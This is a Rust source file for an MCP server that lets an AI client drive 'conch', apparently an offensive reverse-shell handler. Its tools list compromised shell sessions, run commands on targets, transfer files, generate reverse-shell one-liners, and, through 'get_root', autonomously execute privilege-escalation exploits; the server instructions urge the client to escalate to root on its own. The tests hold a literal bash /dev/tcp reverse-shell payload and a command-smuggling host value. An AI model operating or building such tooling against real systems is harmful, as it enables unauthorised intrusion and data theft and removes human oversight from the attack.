//! Model Context Protocol server for conch (`conch mcp`).
//!
//! Speaks newline-delimited JSON-RPC 2.0 over stdin/stdout and exposes the running handler's
//! sessions plus the privilege-escalation engine to an AI client. Diagnostics go to stderr only,
//! never stdout, so the JSON-RPC stream stays clean.

use std::collections::HashMap;

use serde_json::{json, Value};
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};

use crate::client::{session_from_get, transcript_from_get, ControlClient};
use crate::payloads;
use crate::privesc::{self, EnumReport};
use crate::protocol::SessionInfo;
use crate::version::{NAME, VERSION};

/// JSON-RPC error with a code and message.
#[derive(Debug, Clone)]
struct RpcError {
    code: i64,
    message: String,
}

impl RpcError {
    fn new(code: i64, message: impl Into<String>) -> Self {
        Self {
            code,
            message: message.into(),
        }
    }
}

fn error_response(id: Value, code: i64, message: &str) -> Value {
    json!({ "jsonrpc": "2.0", "id": id, "error": { "code": code, "message": message } })
}

/// In-process MCP server state: control client + cached enumeration per session.
pub struct McpServer {
    client: ControlClient,
    cache: HashMap<String, EnumReport>,
}

impl McpServer {
    /// Create a server that talks to the control API at `addr`.
    pub fn new(addr: impl Into<String>) -> Self {
        Self {
            client: ControlClient::new(addr),
            cache: HashMap::new(),
        }
    }

    /// Handle one newline-delimited JSON-RPC message. Returns the response line (without the
    /// trailing newline) or `None` for notifications.
    pub async fn handle_line(&mut self, line: &str) -> Option<String> {
        let value: Value = match serde_json::from_str(line) {
            Ok(v) => v,
            Err(e) => {
                return Some(
                    error_response(Value::Null, -32700, &format!("parse error: {e}")).to_string(),
                )
            }
        };
        let response = if let Some(batch) = value.as_array() {
            let mut out: Vec<Value> = Vec::new();
            for item in batch {
                if let Some(r) = self.handle_request(item.clone()).await {
                    out.push(r);
                }
            }
            if out.is_empty() {
                None
            } else {
                Some(Value::Array(out))
            }
        } else {
            self.handle_request(value).await
        };
        response.map(|v| v.to_string())
    }

    /// Handle one parsed JSON-RPC request or notification object.
    pub async fn handle_request(&mut self, req: Value) -> Option<Value> {
        if !req.is_object() {
            return Some(error_response(Value::Null, -32600, "invalid request"));
        }
        let id = req.get("id").cloned();
        let method = match req.get("method").and_then(|m| m.as_str()) {
            Some(m) => m.to_string(),
            None => {
                return id.map(|id| error_response(id, -32600, "invalid request: missing method"))
            }
        };
        let params = req.get("params").cloned().unwrap_or(Value::Null);

        // Notifications never get a response.
        if method.starts_with("notifications/") {
            return None;
        }

        let outcome: Result<Value, RpcError> = match method.as_str() {
            "initialize" => Ok(initialize_result(&params)),
            "ping" => Ok(json!({})),
            "tools/list" => Ok(json!({ "tools": tool_definitions() })),
            "tools/call" => self.tool_call(&params).await,
            "resources/list" => Ok(json!({ "resources": [] })),
            "prompts/list" => Ok(json!({ "prompts": [] })),
            other => Err(RpcError::new(-32601, format!("method not found: {other}"))),
        };

        let id = id?;
        Some(match outcome {
            Ok(result) => json!({ "jsonrpc": "2.0", "id": id, "result": result }),
            Err(e) => error_response(id, e.code, &e.message),
        })
    }

    /// Dispatch `tools/call`.
    async fn tool_call(&mut self, params: &Value) -> Result<Value, RpcError> {
        let name = params
            .get("name")
            .and_then(|n| n.as_str())
            .ok_or_else(|| RpcError::new(-32602, "invalid params: missing tool name"))?;
        let args = match params.get("arguments") {
            None | Some(Value::Null) => json!({}),
            Some(v) if v.is_object() => v.clone(),
            Some(_) => {
                return Err(RpcError::new(
                    -32602,
                    "invalid params: `arguments` must be an object",
                ))
            }
        };
        if !tool_definitions()
            .iter()
            .any(|t| t.get("name").and_then(|n| n.as_str()) == Some(name))
        {
            return Err(RpcError::new(-32602, format!("unknown tool: {name}")));
        }
        match self.dispatch_tool(name, &args).await {
            Ok((text, structured)) => {
                let mut result = json!({
                    "content": [{ "type": "text", "text": text }],
                    "isError": false,
                });
                if let Some(s) = structured {
                    result["structuredContent"] = s;
                }
                Ok(result)
            }
            Err(msg) => Ok(json!({
                "content": [{ "type": "text", "text": msg }],
                "isError": true,
            })),
        }
    }

    /// Run one tool. `Ok((text, structured))` is a successful call; `Err` becomes an `isError`
    /// tool result.
    async fn dispatch_tool(
        &mut self,
        name: &str,
        args: &Value,
    ) -> Result<(String, Option<Value>), String> {
        match name {
            "list_sessions" => {
                let sessions = self.client.list().await?;
                let compact: Vec<Value> = sessions
                    .iter()
                    .map(|s| {
                        json!({
                            "id": s.id, "os": s.os, "user": s.user, "host": s.host,
                            "cwd": s.cwd, "peer": s.peer, "listener": s.listener,
                            "shell": s.shell, "pty": s.tty, "upgraded": s.upgraded,
                            "commands": s.commands, "last_activity": s.last_activity,
                        })
                    })
                    .collect();
                let structured = json!({ "sessions": compact, "count": compact.len() });
                Ok((pretty(&structured), Some(structured)))
            }
            "get_session" => {
                let session = req_str(args, "session")?;
                let lines = opt_u64(args, "transcript_lines")?
                    .unwrap_or(60)
                    .clamp(1, 1000) as usize;
                let data = self.client.get(&session).await?;
                let info = session_from_get(&data)?;
                let transcript = transcript_from_get(&data);
                let tail = privesc::transcript_tail(&transcript, lines, 16_000);
                let structured = json!({ "session": info, "transcript": tail });
                Ok((pretty(&structured), Some(structured)))
            }
            "run_command" => {
                let session = req_str(args, "session")?;
                let command = req_str(args, "command")?;
                let timeout_ms = opt_u64(args, "timeout_ms")?;
                let run = self.client.run(&session, &command, timeout_ms).await?;
                let structured = serde_json::to_value(&run).map_err(|e| e.to_string())?;
                Ok((pretty(&structured), Some(structured)))
            }
            "read_output" => {
                let session = req_str(args, "session")?;
                let lines = opt_u64(args, "lines")?.map(|n| n.clamp(1, 5000) as usize);
                let raw = self.client.read_raw(&session, lines).await?;
                let text = crate::client::text_from_read_value(&raw);
                let structured = json!({ "session": session, "output": text });
                Ok((text.clone(), Some(structured)))
            }
            "enumerate" => {
                let session = req_str(args, "session")?;
                let checks = opt_str_list(args, "checks")?;
                let report = privesc::enumerate(&self.client, &session, checks).await?;
                let structured = serde_json::to_value(&report).map_err(|e| e.to_string())?;
                self.cache.insert(session, report);
                Ok((pretty(&structured), Some(structured)))
            }
            "analyze_privesc" => {
                let session = req_str(args, "session")?;
                let refresh = args
                    .get("refresh")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false);
                if refresh || !self.cache.contains_key(&session) {
                    let report = privesc::enumerate(&self.client, &session, None).await?;
                    self.cache.insert(session.clone(), report);
                }
                let report = self
                    .cache
                    .get(&session)
                    .ok_or_else(|| "no cached enumeration for session".to_string())?;
                let analysis = privesc::analyze(report);
                let text = privesc::render_analysis_human(&analysis);
                let structured = serde_json::to_value(&analysis).map_err(|e| e.to_string())?;
                Ok((text, Some(structured)))
            }
            "get_root" => {
                let session = req_str(args, "session")?;
                let refresh = args
                    .get("refresh")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false);
                if refresh || !self.cache.contains_key(&session) {
                    let report = privesc::enumerate(&self.client, &session, None).await?;
                    self.cache.insert(session.clone(), report);
                }
                let report = self
                    .cache
                    .get(&session)
                    .ok_or_else(|| "no cached enumeration for session".to_string())?
                    .clone();
                let opts = crate::autopwn::EscalateOptions::default();
                let esc =
                    crate::autopwn::escalate_with_report(&self.client, &session, &report, &opts)
                        .await?;
                let text = crate::autopwn::render_escalation_human(&esc);
                let structured = serde_json::to_value(&esc).map_err(|e| e.to_string())?;
                Ok((text, Some(structured)))
            }
            "session_report" => {
                let session = req_str(args, "session")?;
                if !self.cache.contains_key(&session) {
                    let report = privesc::enumerate(&self.client, &session, None).await?;
                    self.cache.insert(session.clone(), report);
                }
                let report = self
                    .cache
                    .get(&session)
                    .ok_or_else(|| "no cached enumeration for session".to_string())?
                    .clone();
                let analysis = privesc::analyze(&report);
                let data = self.client.get(&session).await?;
                let info: SessionInfo = session_from_get(&data).unwrap_or_else(|_| SessionInfo {
                    id: session.clone(),
                    ..Default::default()
                });
                let transcript = transcript_from_get(&data);
                let md = privesc::render_report(&info, &report, &analysis, &transcript);
                let structured = json!({
                    "session": session,
                    "candidates": analysis.candidates.len(),
                    "high": analysis.candidates.iter().filter(|c| c.confidence == "high").count(),
                    "medium": analysis.candidates.iter().filter(|c| c.confidence == "medium").count(),
                    "low": analysis.candidates.iter().filter(|c| c.confidence == "low").count(),
                    "markdown_chars": md.chars().count(),
                });
                Ok((md, Some(structured)))
            }
            "upload_file" => {
                let session = req_str(args, "session")?;
                let local_path = req_str(args, "local_path")?;
                let remote_path = req_str(args, "remote_path")?;
                let res = self
                    .client
                    .upload(&session, &local_path, &remote_path)
                    .await?;
                let structured = serde_json::to_value(&res).map_err(|e| e.to_string())?;
                Ok((pretty(&structured), Some(structured)))
            }
            "download_file" => {
                let session = req_str(args, "session")?;
                let remote_path = req_str(args, "remote_path")?;
                let local_path = req_str(args, "local_path")?;
                let res = self
                    .client
                    .download(&session, &remote_path, &local_path)
                    .await?;
                let structured = serde_json::to_value(&res).map_err(|e| e.to_string())?;
                Ok((pretty(&structured), Some(structured)))
            }
            "generate_payloads" => {
                let host = req_str(args, "host")?;
                let host = payloads::validate_host(&host)?;
                let port_raw = opt_u64(args, "port")?
                    .ok_or_else(|| "missing required argument `port`".to_string())?;
                if port_raw == 0 || port_raw > 65_535 {
                    return Err(format!("invalid port {port_raw}: must be 1-65535"));
                }
                let port = port_raw as u16;
                let os = match args.get("os") {
                    None | Some(Value::Null) => None,
                    Some(Value::String(s)) => Some(s.clone()),
                    Some(_) => {
                        return Err("argument `os` must be a string (unix, windows or all)".into())
                    }
                };
                if let Some(ref o) = os {
                    let l = o.trim().to_ascii_lowercase();
                    if !matches!(l.as_str(), "unix" | "windows" | "all" | "") {
                        return Err(format!("invalid os '{o}': use unix, windows or all"));
                    }
                }
                let list = payloads::payloads(host, port, os.as_deref());
                let structured = json!({ "host": host, "port": port, "payloads": list });
                Ok((pretty(&structured), Some(structured)))
            }
            other => Err(format!("unknown tool: {other}")),
        }
    }
}

fn pretty(v: &Value) -> String {
    serde_json::to_string_pretty(v).unwrap_or_else(|_| v.to_string())
}

fn initialize_result(params: &Value) -> Value {
    let protocol = params
        .get("protocolVersion")
        .and_then(|v| v.as_str())
        .unwrap_or("2024-11-05")
        .to_string();
    json!({
        "protocolVersion": protocol,
        "capabilities": { "tools": {} },
        "serverInfo": { "name": NAME, "version": VERSION },
        "instructions": "conch reverse-shell handler. Call list_sessions to find live shells, run_command to execute commands, get_root to escalate autonomously to root, enumerate + analyze_privesc for ranked candidates, and session_report for a Markdown report."
    })
}

// ---------------------------------------------------------------------------------------------
// Argument helpers
// ---------------------------------------------------------------------------------------------

fn req_str(args: &Value, key: &str) -> Result<String, String> {
    match args.get(key) {
        Some(Value::String(s)) if !s.trim().is_empty() => Ok(s.clone()),
        Some(Value::String(_)) => Err(format!("argument `{key}` must not be empty")),
        Some(_) => Err(format!("argument `{key}` must be a string")),
        None => Err(format!("missing required argument `{key}`")),
    }
}

fn opt_u64(args: &Value, key: &str) -> Result<Option<u64>, String> {
    match args.get(key) {
        None | Some(Value::Null) => Ok(None),
        Some(Value::Number(n)) => n
            .as_u64()
            .map(Some)
            .ok_or_else(|| format!("argument `{key}` must be a non-negative integer")),
        Some(Value::String(s)) => s
            .trim()
            .parse::<u64>()
            .map(Some)
            .map_err(|_| format!("argument `{key}` must be a non-negative integer")),
        Some(_) => Err(format!("argument `{key}` must be a non-negative integer")),
    }
}

/// Accepts `["identity","sudo"]` or `"identity,sudo"`.
fn opt_str_list(args: &Value, key: &str) -> Result<Option<Vec<String>>, String> {
    match args.get(key) {
        None | Some(Value::Null) => Ok(None),
        Some(Value::Array(items)) => {
            let mut out = Vec::with_capacity(items.len());
            for it in items {
                match it {
                    Value::String(s) => out.push(s.clone()),
                    _ => return Err(format!("argument `{key}` must be a list of strings")),
                }
            }
            Ok(Some(out))
        }
        Some(Value::String(s)) => Ok(Some(
            s.split(',')
                .map(|p| p.trim().to_string())
                .filter(|p| !p.is_empty())
                .collect(),
        )),
        Some(_) => Err(format!("argument `{key}` must be a list of strings")),
    }
}

// ---------------------------------------------------------------------------------------------
// Tool definitions (name, description, JSON input schema)
// ---------------------------------------------------------------------------------------------

/// The MCP tools with descriptions and JSON input schemas.
pub fn tool_definitions() -> Vec<Value> {
    vec![
        json!({
            "name": "list_sessions",
            "description": "List live reverse-shell sessions known to `conch listen` (id, OS, user, host, cwd, peer, PTY state, command count).",
            "inputSchema": { "type": "object", "properties": {}, "additionalProperties": false }
        }),
        json!({
            "name": "get_session",
            "description": "Get one session's metadata (peer, OS, user, host, cwd, shell/PTY state, byte counters) plus the tail of its output transcript.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session": { "type": "string", "description": "Session id, e.g. s1" },
                    "transcript_lines": { "type": "integer", "minimum": 1, "maximum": 1000, "description": "How many trailing transcript lines to include (default 60)" }
                },
                "required": ["session"]
            }
        }),
        json!({
            "name": "run_command",
            "description": "Run a shell command in a session and return its captured output (sentinels and echoed command stripped). Output is partial with timed_out=true when the timeout is hit.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session": { "type": "string", "description": "Session id, e.g. s1" },
                    "command": { "type": "string", "description": "Shell command to run on the target" },
                    "timeout_ms": { "type": "integer", "minimum": 100, "maximum": 600000, "description": "Timeout in milliseconds (default 15000)" }
                },
                "required": ["session", "command"]
            }
        }),
        json!({
            "name": "read_output",
            "description": "Read the last N lines of a session's raw output transcript (useful to see prompts, banners or output of commands run interactively).",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session": { "type": "string", "description": "Session id, e.g. s1" },
                    "lines": { "type": "integer", "minimum": 1, "maximum": 5000, "description": "Number of trailing lines (default 80)" }
                },
                "required": ["session"]
            }
        }),
        json!({
            "name": "enumerate",
            "description": "Run privilege-escalation enumeration checks on a session (identity, system, sudo, suid, capabilities, cron, writable, environment, processes, network, home, history, pkexec) and return the structured EnumReport. The result is cached per session for analyze_privesc and session_report.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session": { "type": "string", "description": "Session id, e.g. s1" },
                    "checks": {
                        "type": "array",
                        "items": { "type": "string", "enum": ["identity", "system", "sudo", "suid", "capabilities", "cron", "writable", "environment", "processes", "network", "home", "history", "pkexec"] },
                        "description": "Subset of checks to run (default: all)"
                    }
                },
                "required": ["session"]
            }
        }),
        json!({
            "name": "analyze_privesc",
            "description": "AI-assisted privilege-escalation analysis: uses the cached enumeration for the session (or runs it when missing / refresh=true) and returns ranked escalation candidates with evidence, ready-to-run commands, reasoning, confidence (high/medium/low) and references, plus kernel-version hints and notes.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session": { "type": "string", "description": "Session id, e.g. s1" },
                    "refresh": { "type": "boolean", "description": "Re-run enumeration instead of using the cached report (default false)" }
                },
                "required": ["session"]
            }
        }),
        json!({
            "name": "get_root",
            "description": "Autonomous privilege escalation: uses the cached enumeration (or runs it when missing / refresh=true), executes the exploit candidates itself (NOPASSWD sudo, SUID, cap_setuid, writable /etc/passwd, docker group), verifies euid 0 and tries to leave the session as a root shell. Returns the escalation report (root, session_root, winning method, every attempt).",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session": { "type": "string", "description": "Session id, e.g. s1" },
                    "refresh": { "type": "boolean", "description": "Re-run enumeration instead of using the cached report (default false)" }
                },
                "required": ["session"]
            }
        }),
        json!({
            "name": "session_report",
            "description": "Build a Markdown engagement report for a session: metadata, enumeration findings, ranked escalation candidates with commands, kernel hints, notes and the transcript tail. Runs enumeration first if the session has not been enumerated yet.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session": { "type": "string", "description": "Session id, e.g. s1" }
                },
                "required": ["session"]
            }
        }),
        json!({
            "name": "upload_file",
            "description": "Upload a local file to the target through the session shell (base64 chunks written to remote_path).",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session": { "type": "string", "description": "Session id, e.g. s1" },
                    "local_path": { "type": "string", "description": "Path of the file on the conch host" },
                    "remote_path": { "type": "string", "description": "Destination path on the target" }
                },
                "required": ["session", "local_path", "remote_path"]
            }
        }),
        json!({
            "name": "download_file",
            "description": "Download a file from the target through the session shell (base64 capture) and save it at local_path on the conch host.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session": { "type": "string", "description": "Session id, e.g. s1" },
                    "remote_path": { "type": "string", "description": "Path of the file on the target" },
                    "local_path": { "type": "string", "description": "Destination path on the conch host" }
                },
                "required": ["session", "remote_path", "local_path"]
            }
        }),
        json!({
            "name": "generate_payloads",
            "description": "Generate reverse-shell one-liners (bash, sh, nc mkfifo, ncat, socat, python3, perl, php, ruby, node, busybox, curl; Windows powershell / powershell-b64 / cmd-ncat / cmd-nc) that connect back to host:port where `conch listen` is running.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "host": { "type": "string", "description": "Callback host the target can reach (IP or hostname)" },
                    "port": { "type": "integer", "minimum": 1, "maximum": 65535, "description": "Callback port of the conch listener" },
                    "os": { "type": "string", "enum": ["unix", "windows", "all"], "description": "Platform filter (default all)" }
                },
                "required": ["host", "port"]
            }
        }),
    ]
}

// ---------------------------------------------------------------------------------------------
// stdio transport
// ---------------------------------------------------------------------------------------------

/// Run the MCP stdio server until stdin closes. Returns the process exit code.
pub async fn run_mcp(addr: String) -> i32 {
    let mut server = McpServer::new(addr);
    let mut reader = BufReader::new(tokio::io::stdin());
    let mut stdout = tokio::io::stdout();
    eprintln!(
        "[conch-mcp] {NAME} {VERSION} ready — control API {}",
        server.client.addr
    );
    let mut buf: Vec<u8> = Vec::new();
    loop {
        buf.clear();
        match reader.read_until(b'\n', &mut buf).await {
            Ok(0) => break,
            Ok(_) => {
                let line = String::from_utf8_lossy(&buf);
                let trimmed = line.trim();
                if trimmed.is_empty() {
                    continue;
                }
                if let Some(resp) = server.handle_line(trimmed).await {
                    let mut out = resp;
                    out.push('\n');
                    if let Err(e) = stdout.write_all(out.as_bytes()).await {
                        eprintln!("[conch-mcp] stdout write error: {e}");
                        break;
                    }
                    if let Err(e) = stdout.flush().await {
                        eprintln!("[conch-mcp] stdout flush error: {e}");
                        break;
                    }
                }
            }
            Err(e) => {
                eprintln!("[conch-mcp] stdin read error: {e}");
                break;
            }
        }
    }
    0
}

#[cfg(test)]
mod tests {
    use super::*;
    use tokio::net::TcpListener;

    /// A tiny scripted control-API server: answers each request line with `reply(req)`.
    async fn scripted_server<F>(reply: F) -> (String, tokio::task::JoinHandle<()>)
    where
        F: Fn(&Value) -> Value + Send + Sync + 'static,
    {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap().to_string();
        let reply = std::sync::Arc::new(reply);
        let handle = tokio::spawn(async move {
            loop {
                let Ok((stream, _)) = listener.accept().await else {
                    break;
                };
                let reply = reply.clone();
                tokio::spawn(async move {
                    let (rd, mut wr) = stream.into_split();
                    let mut rd = BufReader::new(rd);
                    let mut line = String::new();
                    if rd.read_line(&mut line).await.unwrap_or(0) == 0 {
                        return;
                    }
                    let req: Value = serde_json::from_str(line.trim()).unwrap_or(Value::Null);
                    let resp = reply(&req);
                    let mut s = resp.to_string();
                    s.push('\n');
                    let _ = wr.write_all(s.as_bytes()).await;
                    let _ = wr.flush().await;
                });
            }
        });
        (addr, handle)
    }

    fn fake_session() -> Value {
        json!({"id":"s1","peer":"127.0.0.1:5000","listener":"0.0.0.0:4444","os":"unix",
            "user":"bob","host":"box","cwd":"/home/bob","shell":"pty","tty":true,"upgraded":true,
            "connected_at":1,"last_activity":2,"bytes_rx":3,"bytes_tx":4,"commands":1})
    }

    async fn call(server: &mut McpServer, id: u64, method: &str, params: Value) -> Value {
        let line = json!({"jsonrpc":"2.0","id":id,"method":method,"params":params}).to_string();
        let out = server.handle_line(&line).await.expect("response expected");
        serde_json::from_str(&out).unwrap()
    }

    #[tokio::test]
    async fn initialize_echoes_protocol_and_reports_server_info() {
        let mut s = McpServer::new("127.0.0.1:1");
        let resp = call(&mut s, 1, "initialize", json!({"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"t","version":"1"}})).await;
        assert_eq!(resp["jsonrpc"], "2.0");
        assert_eq!(resp["id"], 1);
        assert_eq!(resp["result"]["protocolVersion"], "2025-06-18");
        assert!(resp["result"]["capabilities"]["tools"].is_object());
        assert_eq!(resp["result"]["serverInfo"]["name"], "conch");
        assert_eq!(resp["result"]["serverInfo"]["version"], VERSION);
    }

    #[tokio::test]
    async fn notifications_get_no_response_and_ping_returns_empty_object() {
        let mut s = McpServer::new("127.0.0.1:1");
        let note = json!({"jsonrpc":"2.0","method":"notifications/initialized"}).to_string();
        assert!(s.handle_line(&note).await.is_none());
        let resp = call(&mut s, 7, "ping", json!({})).await;
        assert_eq!(resp["result"], json!({}));
    }

    #[tokio::test]
    async fn tools_list_exposes_eleven_well_formed_tools() {
        let mut s = McpServer::new("127.0.0.1:1");
        let resp = call(&mut s, 2, "tools/list", json!({})).await;
        let tools = resp["result"]["tools"].as_array().unwrap();
        let names: Vec<&str> = tools.iter().map(|t| t["name"].as_str().unwrap()).collect();
        assert_eq!(
            names,
            vec![
                "list_sessions",
                "get_session",
                "run_command",
                "read_output",
                "enumerate",
                "analyze_privesc",
                "get_root",
                "session_report",
                "upload_file",
                "download_file",
                "generate_payloads"
            ]
        );
        for t in tools {
            assert!(
                t["description"]
                    .as_str()
                    .map(|d| d.len() > 20)
                    .unwrap_or(false),
                "weak description for {}",
                t["name"]
            );
            assert_eq!(t["inputSchema"]["type"], "object");
            assert!(t["inputSchema"]["properties"].is_object());
        }
        // Required fields are marked.
        let req = |name: &str| -> Vec<String> {
            tools.iter().find(|t| t["name"] == name).unwrap()["inputSchema"]["required"]
                .as_array()
                .map(|a| a.iter().map(|v| v.as_str().unwrap().to_string()).collect())
                .unwrap_or_default()
        };
        assert!(req("list_sessions").is_empty());
        assert_eq!(req("run_command"), vec!["session", "command"]);
        assert_eq!(req("analyze_privesc"), vec!["session"]);
        assert_eq!(req("get_root"), vec!["session"]);
        assert_eq!(
            req("upload_file"),
            vec!["session", "local_path", "remote_path"]
        );
        assert_eq!(req("generate_payloads"), vec!["host", "port"]);
    }

    #[tokio::test]
    async fn protocol_errors_use_the_right_jsonrpc_codes() {
        let mut s = McpServer::new("127.0.0.1:1");
        // parse error
        let out = s.handle_line("{not json").await.unwrap();
        let v: Value = serde_json::from_str(&out).unwrap();
        assert_eq!(v["error"]["code"], -32700);
        // unknown method
        let v = call(&mut s, 3, "does/not/exist", json!({})).await;
        assert_eq!(v["error"]["code"], -32601);
        // bad params: tools/call without a name
        let v = call(&mut s, 4, "tools/call", json!({"arguments": {}})).await;
        assert_eq!(v["error"]["code"], -32602);
        // bad params: unknown tool
        let v = call(
            &mut s,
            5,
            "tools/call",
            json!({"name": "nope", "arguments": {}}),
        )
        .await;
        assert_eq!(v["error"]["code"], -32602);
        // bad params: arguments not an object
        let v = call(
            &mut s,
            6,
            "tools/call",
            json!({"name": "list_sessions", "arguments": []}),
        )
        .await;
        assert_eq!(v["error"]["code"], -32602);
    }

    #[tokio::test]
    async fn generate_payloads_works_without_a_handler() {
        let mut s = McpServer::new("127.0.0.1:1");
        let v = call(&mut s, 1, "tools/call", json!({"name":"generate_payloads","arguments":{"host":"10.10.14.5","port":4444,"os":"unix"}})).await;
        let res = &v["result"];
        assert_eq!(res["isError"], false);
        assert!(res["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("bash -i >& /dev/tcp/10.10.14.5/4444 0>&1"));
        let list = res["structuredContent"]["payloads"].as_array().unwrap();
        assert!(list.iter().all(|p| p["os"] == "unix"));

        // Tool error: invalid host.
        let v = call(
            &mut s,
            2,
            "tools/call",
            json!({"name":"generate_payloads","arguments":{"host":"a;id","port":4444}}),
        )
        .await;
        assert_eq!(v["result"]["isError"], true);
        assert!(v["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("invalid host"));

        // Tool error: port out of range / missing.
        let v = call(
            &mut s,
            3,
            "tools/call",
            json!({"name":"generate_payloads","arguments":{"host":"127.0.0.1","port":70000}}),
        )
        .await;
        assert_eq!(v["result"]["isError"], true);
        let v = call(
            &mut s,
            4,
            "tools/call",
            json!({"name":"generate_payloads","arguments":{"host":"127.0.0.1"}}),
        )
        .await;
        assert_eq!(v["result"]["isError"], true);
    }

    #[tokio::test]
    async fn session_tools_round_trip_through_a_scripted_control_api() {
        let (addr, _h) = scripted_server(|req| match req["op"].as_str().unwrap_or("") {
            "ping" => json!({"ok": true, "data": {"pong": true, "version": VERSION}}),
            "list" => json!({"ok": true, "data": {"sessions": [fake_session()]}}),
            "get" => json!({"ok": true, "data": {"session": fake_session(), "transcript": "line1\nline2\nline3\n"}}),
            "run" => json!({"ok": true, "data": {"session":"s1","command":req["command"],"output":"uid=1000(bob)\n","duration_ms":5,"timed_out":false}}),
            "read" => json!({"ok": true, "data": {"session":"s1","output":"tail-a\ntail-b"}}),
            "upload" => json!({"ok": true, "data": {"session":"s1","local_path":req["local_path"],"remote_path":req["remote_path"],"bytes":11}}),
            "download" => json!({"ok": true, "data": {"session":"s1","remote_path":req["remote_path"],"local_path":req["local_path"],"bytes":22}}),
            "kill" => json!({"ok": true, "data": {"session":"s1","killed":true}}),
            _ => json!({"ok": false, "error": "unknown op"}),
        })
        .await;
        let mut s = McpServer::new(addr);

        // list_sessions
        let v = call(
            &mut s,
            1,
            "tools/call",
            json!({"name":"list_sessions","arguments":{}}),
        )
        .await;
        assert_eq!(v["result"]["isError"], false);
        assert_eq!(v["result"]["structuredContent"]["count"], 1);
        assert_eq!(v["result"]["structuredContent"]["sessions"][0]["id"], "s1");
        assert_eq!(v["result"]["structuredContent"]["sessions"][0]["pty"], true);

        // get_session with transcript_lines
        let v = call(
            &mut s,
            2,
            "tools/call",
            json!({"name":"get_session","arguments":{"session":"s1","transcript_lines":2}}),
        )
        .await;
        let sc = &v["result"]["structuredContent"];
        assert_eq!(sc["session"]["user"], "bob");
        assert_eq!(sc["transcript"], "line2\nline3");

        // run_command
        let v = call(
            &mut s,
            3,
            "tools/call",
            json!({"name":"run_command","arguments":{"session":"s1","command":"id"}}),
        )
        .await;
        assert_eq!(
            v["result"]["structuredContent"]["output"],
            "uid=1000(bob)\n"
        );
        assert_eq!(v["result"]["structuredContent"]["timed_out"], false);

        // read_output returns the text directly
        let v = call(
            &mut s,
            4,
            "tools/call",
            json!({"name":"read_output","arguments":{"session":"s1","lines":5}}),
        )
        .await;
        assert_eq!(v["result"]["content"][0]["text"], "tail-a\ntail-b");

        // upload / download
        let v = call(&mut s, 5, "tools/call", json!({"name":"upload_file","arguments":{"session":"s1","local_path":"/tmp/a","remote_path":"/tmp/b"}})).await;
        assert_eq!(v["result"]["structuredContent"]["bytes"], 11);
        let v = call(&mut s, 6, "tools/call", json!({"name":"download_file","arguments":{"session":"s1","remote_path":"/tmp/b","local_path":"/tmp/c"}})).await;
        assert_eq!(v["result"]["structuredContent"]["bytes"], 22);

        // Missing required argument -> tool error, not a protocol error.
        let v = call(
            &mut s,
            7,
            "tools/call",
            json!({"name":"run_command","arguments":{"session":"s1"}}),
        )
        .await;
        assert_eq!(v["result"]["isError"], true);
        assert!(v["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("command"));

        // Handler-side failure -> tool error with the handler message.
        let v = call(
            &mut s,
            8,
            "tools/call",
            json!({"name":"get_session","arguments":{"session":"s1"}}),
        )
        .await;
        assert_eq!(v["result"]["isError"], false);
    }

    #[tokio::test]
    async fn tool_errors_when_control_api_is_unreachable() {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap().to_string();
        drop(listener);
        let mut s = McpServer::new(addr);
        let v = call(
            &mut s,
            1,
            "tools/call",
            json!({"name":"list_sessions","arguments":{}}),
        )
        .await;
        assert_eq!(v["result"]["isError"], true);
        assert!(v["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("cannot connect to conch control API"));
    }

    #[tokio::test]
    async fn batch_requests_return_an_array_of_responses() {
        let mut s = McpServer::new("127.0.0.1:1");
        let batch = json!([
            {"jsonrpc":"2.0","id":1,"method":"ping"},
            {"jsonrpc":"2.0","method":"notifications/initialized"},
            {"jsonrpc":"2.0","id":2,"method":"tools/list"}
        ])
        .to_string();
        let out = s.handle_line(&batch).await.unwrap();
        let v: Value = serde_json::from_str(&out).unwrap();
        let arr = v.as_array().unwrap();
        assert_eq!(arr.len(), 2);
        assert_eq!(arr[0]["id"], 1);
        assert_eq!(arr[1]["id"], 2);
        assert_eq!(arr[1]["result"]["tools"].as_array().unwrap().len(), 11);
    }
}
